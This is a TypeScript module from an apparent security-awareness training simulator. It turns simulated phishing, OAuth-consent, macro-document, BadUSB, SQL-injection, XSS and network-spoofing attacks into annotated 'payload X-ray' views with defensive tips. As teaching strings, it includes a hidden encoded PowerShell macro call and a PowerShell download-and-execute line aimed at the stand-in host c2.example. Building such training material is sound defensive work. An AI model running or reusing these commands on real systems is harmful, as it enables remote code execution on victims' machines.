import { getStepTelemetry, type KillChain, type PacketStep } from "./killchains";
import type { PhaseMeta } from "./phases";
import type { ChatPayload, EmailPayload, RedFlag, UrlPayload } from "./types";

/**
 * Payload X-Ray data layer (Phase E).
 *
 * Turns whatever the attacker "sent" in a phase/scenario into inspectable
 * contents: delivery envelope, embedded links/files/scripts/scopes decoded to
 * their real destinations, redacted embedded code, and deception anatomy.
 * All content is simulated placeholders derived from existing artifact text —
 * embeds are inert text, never navigable links.
 */

export type PayloadKind =
  | "email"
  | "fake-login"
  | "consent"
  | "macro-doc"
  | "chat-dm"
  | "push"
  | "usb-files"
  | "web-form"
  | "network-frames"
  | "generic";

export interface PayloadEmbed {
  label: string;
  display: string;
  actual: string;
  verdict: "malicious" | "suspicious" | "benign-looking";
  note: string;
}

export interface DeceptionPoint {
  title: string;
  why: string;
  tell: string;
}

export interface PayloadSpec {
  kind: PayloadKind;
  title: string;
  victimNote: string;
  truthNote: string;
  envelope: { label: string; value: string }[];
  embeds: PayloadEmbed[];
  deception: DeceptionPoint[];
  codeTitle?: string;
  codeBody?: string;
  codeNote?: string;
}

function extractUrls(text: string): string[] {
  const found = text.match(/https?:\/\/[^\s)\]'"<>]+/g) ?? [];
  return [...new Set(found.map((u) => u.replace(/[.,;]+$/, "")))];
}

function linesOf(text: string): string[] {
  return text.split("\n").map((l) => l.trim()).filter(Boolean);
}

const KIND_DECEPTION: Record<PayloadKind, DeceptionPoint[]> = {
  email: [
    { title: "Display-name spoofing", why: "Mail clients headline the friendly display name ('Microsoft 365 Security'), so the brain trusts the brand, not the address.", tell: "Open the message details: judge the actual From / Reply-To domains, never the display name." },
    { title: "Lookalike domain", why: "A zero-for-O (micr0soft-…) or swapped letter reads as correct at a glance, especially under time pressure.", tell: "Read the registrable domain character by character and compare it with the real brand domain." },
    { title: "Manufactured urgency", why: "‘Expires in 2 hours’ suppresses checking — hesitation feels like the risky choice.", tell: "Urgency is a persuasion tool. Slow down, hover the link, check headers first." },
  ],
  "fake-login": [
    { title: "Pixel-perfect brand clone", why: "The page is the real login UI (proxied or copied), so every visual cue says 'trusted'.", tell: "Visuals prove nothing — check the address bar's registrable domain." },
    { title: "Valid TLS padlock", why: "Attackers get free Let's Encrypt certificates in minutes; the padlock only proves encryption, not ownership.", tell: "Padlock ≠ trustworthy. Read login-company-sso.com.edge-auth.net from the right: edge-auth.net owns this page." },
    { title: "Pre-filled trust context", why: "Arriving right after a plausible email/message, the page inherits the lure's credibility.", tell: "Navigate to known SSO addresses directly instead of following message links." },
  ],
  consent: [
    { title: "Genuine Microsoft/Google domain", why: "The consent screen lives on login.microsoftonline.com, so URL filters and padlock checks all pass.", tell: "The danger is not the domain — it's the app name + permission list on this screen." },
    { title: "Innocent app name, dangerous scopes", why: "'Secure PDF Viewer' sounds harmless while requesting Mail.ReadWrite + offline_access.", tell: "Read every scope. Mail/file write + offline_access from an unverified publisher = decline and report." },
    { title: "No password ever asked", why: "Nothing to phish, so password training doesn't trigger — the grant itself is the compromise.", tell: "Consent is a credential. Treat Accept like typing your password into a stranger's page." },
  ],
  "macro-doc": [
    { title: "Perfect timing + confidential hook", why: "A 'Q4 bonus statement' arriving on payroll day matches expectations, so opening it feels routine.", tell: "Unsolicited financial/HR documents are prime lures — verify via a known channel before enabling anything." },
    { title: "'Enable Content' social engineering", why: "Word's own security warning is reframed by the document as a routine formatting step.", tell: "Legitimate documents never need macros from email. Enable Content = run hidden code." },
    { title: "Invisible execution", why: "VBA spawns a hidden, encoded PowerShell — the victim sees a normal document while code runs.", tell: "Office apps spawning shells/cmd is never legitimate. Block internet-origin macros by policy." },
  ],
  "chat-dm": [
    { title: "Too-good-to-be-true prize", why: "Free coins/Nitro exploit excitement and fear of missing out before scrutiny starts.", tell: "Real platforms never award prizes via stranger DMs asking for passwords." },
    { title: "Secrecy pressure", why: "'Don't tell your parents' isolates the victim from the one check that would stop it.", tell: "Any adult discouraging you from telling a trusted adult is a scam tell — stop and tell." },
    { title: "Brand-new account authority", why: "Shiny avatars/bios impersonate helpers or support; there's no history to check.", tell: "Check account age, followers and external badges before trusting DM requests." },
  ],
  push: [
    { title: "Fatigue by repetition", why: "Fifteen buzzing prompts wear down resistance until one tap feels like relief, not approval.", tell: "Unexpected push floods = attack in progress. Deny all, report, change the password." },
    { title: "Fake-IT authority pretext", why: "A message from 'IT helpdesk' urging approval borrows organisational trust.", tell: "Real IT never asks you to approve a push or read back a code. Verify via the official channel." },
    { title: "Blind-approve UI", why: "Simple Approve/Deny hides app/location context, so a foreign sign-in looks identical to yours.", tell: "Number matching + app/location context expose mismatches. Deny anything you didn't start." },
  ],
  "usb-files": [
    { title: "Curiosity label", why: "'Executive Salaries' exploits the urge to peek — finding out whose it is feels helpful.", tell: "Found media is treated as hostile: never plug it in to 'check'; hand it to Security." },
    { title: "Keyboard impersonation", why: "The OS trusts keyboards implicitly, so the drive's keystrokes are obeyed instantly.", tell: "A 'storage' device that types by itself is BadUSB. Allowlist device IDs by policy." },
    { title: "Speed beats reaction", why: "The full payload types in ~2 seconds — faster than any human can intervene.", tell: "Prevention is the only layer: device control + reporting culture, not vigilance after plug-in." },
  ],
  "web-form": [
    { title: "Input becomes code", why: "The app pastes your text into SQL/HTML, so form fields stop being data and become instructions.", tell: "Treat every input as hostile: prepared statements, output escaping, least-privilege DB." },
    { title: "Verbose error leakage", why: "Database errors returned to the page teach the attacker the schema for free.", tell: "Generic error pages in production; alert on quote/SQL-pattern probes in WAF logs." },
  ],
  "network-frames": [
    { title: " unauthenticated trust (ARP/DNS/SSID)", why: "Legacy LAN protocols (ARP, open Wi-Fi names) accept whoever answers loudest — no identity proof exists.", tell: "DAI/DHCP-snooping, WPA3-Enterprise certs and VPNs exist precisely because these protocols can't be trusted." },
    { title: "Silent forwarding", why: "With ip_forward enabled the victim stays online — no outage prompts suspicion while packets are copied.", tell: "Gateway MAC suddenly changing, cert warnings, duplicate-IP alerts are the visible tells." },
  ],
  generic: [
    { title: "Preparation is invisible", why: "Recon and infra setup happen off the victim's network, so nothing feels 'under attack' yet.", tell: "Defenders compete on surface monitoring: lookalike domains, new certs, leaked-credential alerts." },
  ],
};

const CHAIN_DECEPTION: Record<string, DeceptionPoint[]> = {
  "kc-kids-coins": [
    { title: "Secrecy demand", why: "'Don't tell your parents or the prize cancels' keeps the one protective adult out of the loop.", tell: "Secrets from parents about passwords = stop immediately and show a trusted adult." },
  ],
  "kc-aitm-proxy": [
    { title: "MFA relayed, not bypassed", why: "The victim completes real MFA — the proxy just forwards it and steals the resulting cookie.", tell: "Only origin-bound passkeys (FIDO2) break this: they refuse to sign for the wrong domain." },
  ],
  "kc-oauth-consent": [
    { title: "Persistence without password", why: "offline_access issues a refresh token that survives password resets — revoking the app grant is the only eviction.", tell: "Audit consent grants; alert on 'Consent to application' + unverified publishers." },
  ],
  "kc-arp-mitm": [
    { title: "Gratuitous ARP trust", why: "Hosts cache ARP replies without asking who sent them, from anyone on the segment.", tell: "DAI + DHCP snooping validate ARP against trusted bindings at the switch." },
  ],
  "kc-evil-twin": [
    { title: "Stronger-signal clone", why: "Devices roam to the loudest matching SSID — the rogue AP wins by physics, not hacking.", tell: "Disable auto-join; captive portals must never ask for corporate SSO passwords." },
  ],
};

function codeFor(kind: PayloadKind, step: PacketStep): { codeTitle?: string; codeBody?: string; codeNote?: string } {
  const body = step.artifactBody;
  if (kind === "macro-doc") {
    return {
      codeTitle: "Embedded VBA macro (simulated, redacted)",
      codeBody: [
        "Sub AutoOpen()",
        "  ' hidden — runs when the victim clicks Enable Content",
        '  Shell "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3…"',
        "End Sub",
        "",
        `Observed artifact: ${linesOf(body).slice(0, 2).join(" | ")}`,
      ].join("\n"),
      codeNote: "winword.exe → cmd.exe → powershell.exe is the process tree to alert on. Real payload bytes are never shown.",
    };
  }
  if (kind === "web-form" && /OR\s+'1'='1'/i.test(body)) {
    return {
      codeTitle: "Injected SQL payload (simulated)",
      codeBody: linesOf(body).slice(0, 3).join("\n"),
      codeNote: "The trailing -- comments out the password check. Prepared statements reduce this to a literal username lookup.",
    };
  }
  if (kind === "web-form" && /onerror/i.test(body)) {
    return {
      codeTitle: "Stored XSS payload (simulated)",
      codeBody: linesOf(body).slice(0, 2).join("\n"),
      codeNote: "Stored in the DB and executed in every viewer's browser. HttpOnly + CSP + escaping neutralise it.",
    };
  }
  if (kind === "usb-files") {
    return {
      codeTitle: "BadUSB keystroke script (simulated)",
      codeBody: [
        "WIN+R",
        "powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('https://c2.example/p.ps1')",
        "",
        `Observed artifact: ${linesOf(body).slice(0, 2).join(" | ")}`,
      ].join("\n"),
      codeNote: "Typed at machine speed as a fake keyboard. Shown as a teaching transcript, not a runnable script file.",
    };
  }
  if (kind === "consent") {
    return {
      codeTitle: "Authorize URL, decoded (simulated values)",
      codeBody: linesOf(body).slice(0, 4).join("\n") || "client_id=<rogue-app> • scope=Mail.ReadWrite Files.ReadWrite.All offline_access • redirect_uri=https://collector.example/cb",
      codeNote: "Parse every parameter: scope = what the app may do as you; redirect_uri = where the code (and token) goes.",
    };
  }
  return {};
}

export function payloadFor(chain: KillChain, meta: PhaseMeta, step: PacketStep): PayloadSpec {
  const tel = getStepTelemetry(step);
  // Fall back to URLs from earlier steps of this chain (e.g. the SMTP envelope
  // phase holds the lookalike domain the inbox phase's button points to).
  const urls =
    extractUrls(step.artifactBody).length > 0
      ? extractUrls(step.artifactBody)
      : extractUrls(chain.steps.map((s) => s.artifactBody).join("\n")).slice(0, 3);
  let kind: PayloadKind = "generic";

  if (meta.scene === "oauth-consent") kind = "consent";
  else if (meta.scene === "word-macro") kind = "macro-doc";
  else if (meta.scene === "phone-mfa") kind = "push";
  else if (meta.scene === "usb-desktop") kind = "usb-files";
  else if (meta.scene === "email") kind = "email";
  else if (meta.scene === "game-chat") kind = "chat-dm";
  else if (meta.scene === "wifi-portal") kind = "fake-login";
  else if (meta.scene === "browser-idp") kind = "fake-login";
  else if (meta.scene === "webapp" || meta.scene === "browser-xss") kind = "web-form";
  else if (meta.scene === "network") kind = "network-frames";
  else if (meta.packetPattern === "smtp") kind = "email";
  else if (meta.packetPattern === "push") kind = "push";
  else if (meta.packetPattern === "oauth") kind = "consent";
  else if (meta.packetPattern === "exec") kind = "macro-doc";
  else if (meta.packetPattern === "arp") kind = "network-frames";
  else if (meta.packetPattern === "http") kind = "fake-login";

  const isPrepPhase = meta.isPrePhase === true;
  const title = isPrepPhase
    ? `${chain.shortTitle}: attacker preparation — “${step.artifactTitle}”`
    : `Payload sent this phase: ${step.artifactTitle}`;

  const envelope: { label: string; value: string }[] = [
    { label: "Phase / tactic", value: `${meta.tactic}${step.mitreId ? ` • ${step.mitreId}` : ""}` },
    { label: "Wire flow", value: `${tel.src} → ${tel.dst} (${tel.port})` },
    { label: "Encryption", value: tel.tls },
    { label: "Size", value: tel.bytes },
  ];
  linesOf(step.artifactBody)
    .slice(0, 3)
    .forEach((l, i) => envelope.push({ label: `Artifact line ${i + 1}`, value: l.slice(0, 140) }));

  const embeds: PayloadEmbed[] = [];
  if (kind === "consent") {
    for (const scope of ["Mail.ReadWrite (read/send/delete mail)", "Files.ReadWrite.All (all OneDrive/SharePoint)", "offline_access (persistent refresh token)"]) {
      embeds.push({ label: "OAuth scope requested", display: "Requested permission", actual: scope, verdict: "malicious", note: "Delegated permission granted to the rogue app — acts as the user via Graph API." });
    }
    urls.forEach((u, i) => embeds.push({ label: `Redirect / endpoint ${i + 1}`, display: "App callback", actual: u, verdict: "suspicious", note: "Authorization code is delivered here; tokens are exchanged by the attacker's server." }));
  } else if (kind === "macro-doc" || kind === "usb-files") {
    embeds.push({ label: "Cover content (what victim sees)", display: step.artifactTitle, actual: "Benign-looking document/device contents", verdict: "benign-looking", note: "The visible payload is camouflage — the danger is embedded, next rows." });
    embeds.push({ label: "Embedded executable content", display: "Hidden macro / keystroke script", actual: codeFor(kind, step).codeBody ? "See embedded code tab content below" : "Hidden in artifact", verdict: "malicious", note: "Runs only on the trigger action (Enable Content / plug-in). Code shown redacted in the code block." });
    urls.forEach((u, i) => embeds.push({ label: `Embedded URL ${i + 1}`, display: "Hidden in code", actual: u, verdict: "malicious", note: "Stage-2 download / C2 endpoint fetched by the embedded code." }));
  } else if (kind === "web-form") {
    embeds.push({ label: "Submitted field payload", display: "Normal-looking form input", actual: linesOf(step.artifactBody).slice(0, 2).join(" ") || step.artifactTitle, verdict: "malicious", note: "User input is interpreted as code (SQL/HTML) because the app concatenates/renders it unsafely." });
    urls.forEach((u, i) => embeds.push({ label: `Endpoint ${i + 1}`, display: "Form action", actual: u, verdict: "suspicious", note: "Where the submitted data is sent." }));
  } else if (kind === "network-frames") {
    linesOf(step.artifactBody).slice(0, 3).forEach((l, i) =>
      embeds.push({ label: `Forged frame ${i + 1}`, display: "Looks like a normal network reply", actual: l, verdict: "malicious", note: "Unauthenticated protocol fields (ARP/DNS/SSID) replaced with attacker values." })
    );
  } else if (kind === "push") {
    embeds.push({ label: "Push notification", display: "Approve sign-in?", actual: `${meta.tactic} push to authenticator (unknown location)`, verdict: "malicious", note: "Triggered by attacker sign-ins with a leaked password — not by the victim." });
    embeds.push({ label: "Pretext message", display: "IT helpdesk DM", actual: linesOf(step.artifactBody).slice(0, 2).join(" ") || step.artifactTitle, verdict: "malicious", note: "Fake-IT urgency steers the victim to approve the attacker's push." });
  } else {
    urls.forEach((u, i) =>
      embeds.push({
        label: `Link / endpoint ${i + 1}`,
        display: i === 0 ? "Button or link text in lure" : "Embedded URL",
        actual: u,
        verdict: "malicious",
        note: kind === "fake-login" ? "Real destination behind the trusted-looking link/page." : "Destination decoded from the artifact.",
      })
    );
    embeds.push({ label: "Lure content", display: step.artifactTitle, actual: linesOf(step.artifactBody).slice(0, 2).join(" ") || step.title, verdict: "suspicious", note: "What the victim is shown to build trust and urgency." });
  }
  if (isPrepPhase || kind === "generic") {
    embeds.unshift({ label: "Sent to victim in this phase", display: "Nothing yet", actual: "No payload delivered — recon/infra only", verdict: "benign-looking", note: "Preparation happens off-network: domains, certs, app registrations, OSINT." });
  }

  const deception = [...(CHAIN_DECEPTION[chain.id] ?? []), ...KIND_DECEPTION[kind]];
  const code = codeFor(kind, step);

  return {
    kind,
    title,
    victimNote: `${step.title}. ${step.narration}`,
    truthNote: isPrepPhase
      ? "Truth: the victim has seen nothing yet. This phase is invisible preparation — defenders compete on surface monitoring (lookalike domains, new certs, breach alerts)."
      : `Truth: ${step.howToPrevent}`,
    envelope,
    embeds,
    deception,
    ...code,
  };
}

/** Simulator scenario → PayloadSpec (uses structured payload + redFlags). */
export function payloadForScenario(scenario: {
  title: string;
  channel: "email" | "chat" | "url";
  isPhish: boolean;
  payload: EmailPayload | ChatPayload | UrlPayload;
  redFlags: RedFlag[];
}): PayloadSpec {
  const deception: DeceptionPoint[] = scenario.redFlags.map((f) => ({
    title: f.indicator,
    why: f.explanation,
    tell: `Severity ${f.severity}: inspect “${f.indicator}” before acting.`,
  }));
  const verdict = (bad: boolean): PayloadEmbed["verdict"] => (bad ? "malicious" : "benign-looking");

  if (scenario.channel === "email") {
    const p = scenario.payload as EmailPayload;
    const envelope = [
      { label: "From (display)", value: p.senderName },
      { label: "From (actual address)", value: p.senderEmail },
      ...(p.replyTo ? [{ label: "Reply-To", value: p.replyTo }] : []),
      { label: "Return-Path", value: p.headers.returnPath },
      { label: "SPF / DKIM / DMARC", value: `${p.headers.spf} / ${p.headers.dkim} / ${p.headers.dmarc}` },
      ...(p.headers.xOriginatingIp ? [{ label: "X-Originating-IP", value: p.headers.xOriginatingIp }] : []),
      { label: "Subject", value: p.subject },
    ];
    const embeds: PayloadEmbed[] = [
      ...(p.links ?? []).map((l) => ({
        label: "Link in email",
        display: l.label,
        actual: l.href,
        verdict: verdict(scenario.isPhish && Boolean(l.isCredentialForm)),
        note: l.isCredentialForm ? "Opens a credential-harvesting page (simulated)." : "Destination decoded — follow it only in the simulator.",
      })),
      ...(p.attachments ?? []).map((a) => ({
        label: "Attachment",
        display: a.name,
        actual: `${a.name} (${a.size}, ${a.mimeType})`,
        verdict: verdict(scenario.isPhish),
        note: "Never open unexpected attachments outside a sandbox.",
      })),
    ];
    return {
      kind: "email",
      title: `Email payload: ${p.subject}`,
      victimNote: p.bodyHtml,
      truthNote: scenario.isPhish
        ? "Truth: forged sender — authentication results and the reply domain betray it. Report, don't click."
        : "Truth: this sender passes authentication and matches the expected domain — still verify links before acting.",
      envelope,
      embeds,
      deception,
    };
  }

  if (scenario.channel === "chat") {
    const p = scenario.payload as ChatPayload;
    return {
      kind: "chat-dm",
      title: `${p.platform} message payload: ${scenario.title}`,
      victimNote: p.messages.map((m) => m.text).join(" "),
      truthNote: scenario.isPhish
        ? "Truth: the pretext exploits urgency/authority in chat. Verify the sender out-of-band before complying."
        : "Truth: consistent with a legitimate contact — still confirm unusual requests.",
      envelope: [
        { label: "Platform", value: p.platform },
        { label: "Sender", value: `${p.senderName} (${p.senderHandle})` },
        { label: "External badge", value: p.isExternalBadge ? "YES — outside the organisation" : "no" },
      ],
      embeds: p.promptActionLabel
        ? [{ label: "Requested action", display: p.promptActionLabel, actual: "Action the sender wants you to take in chat", verdict: verdict(scenario.isPhish), note: "Complying is the 'click' in chat scenarios." }]
        : [],
      deception,
    };
  }

  const p = scenario.payload as UrlPayload;
  return {
    kind: "fake-login",
    title: `Link payload: ${p.pageTitle}`,
    victimNote: p.bodySummary,
    truthNote: scenario.isPhish
      ? "Truth: the claimed link and the actual destination differ — judge only the actual domain."
      : "Truth: claimed and actual destinations align for this legitimate page.",
    envelope: [
      { label: "Claimed link", value: p.displayUrl },
      { label: "Actual destination", value: p.actualUrl },
      { label: "TLS issuer", value: p.sslIssuer },
      ...(p.punycodeWarning ? [{ label: "Browser warning", value: p.punycodeWarning }] : []),
    ],
    embeds: [
      {
        label: "Destination",
        display: p.displayUrl,
        actual: p.actualUrl,
        verdict: verdict(scenario.isPhish),
        note: p.hasCredentialForm ? "Page contains a sign-in form (credential capture in real attacks)." : "Landing destination decoded.",
      },
    ],
    deception,
  };
}
